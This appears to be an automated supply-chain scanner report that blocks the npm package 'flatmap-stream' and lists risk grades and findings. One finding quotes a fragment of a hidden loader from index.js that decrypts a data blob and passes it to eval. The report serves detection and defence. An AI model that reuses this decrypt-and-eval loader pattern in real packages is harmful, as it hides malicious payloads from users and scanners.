Verdict: **BLOCK**
Grade: **F** (59/100)

Block installation: 1 high-severity finding(s) require rejection or deep manual investigation.

Package: `flatmap-stream`

Block because:
- **HIGH network-exfiltration** — Code reaches a hardcoded public IP / shortener / webhook from a file that also has exec or net capability. (`index.js`)
- **INFO incomplete-evidence** — Install hooks and dependency metadata could not be checked. (`package.json`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: A+ (100/100, weight 15%)
- `dataAccess`: A+ (100/100, weight 15%)
- `networkExposure`: F (30/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: B (85/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: C- (70/100, weight 5%)

Findings:
- **HIGH - network-exfil-or-loader** in `index.js`: Reads a non-code data file and feeds it to eval / new Function — classic stage-2 loader that hides its payload in a blob the static scanner would otherwise treat as inert data.
  Evidence: `bc',key,Buffer.alloc(16));const code=Buffer.concat([d.update(blob),d.final()]).toString();eval(code);`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - missing-package-json** in `package.json`: Install hooks and dependency metadata could not be checked.
  Evidence: `No package.json or Python manifest found in provided source files.`
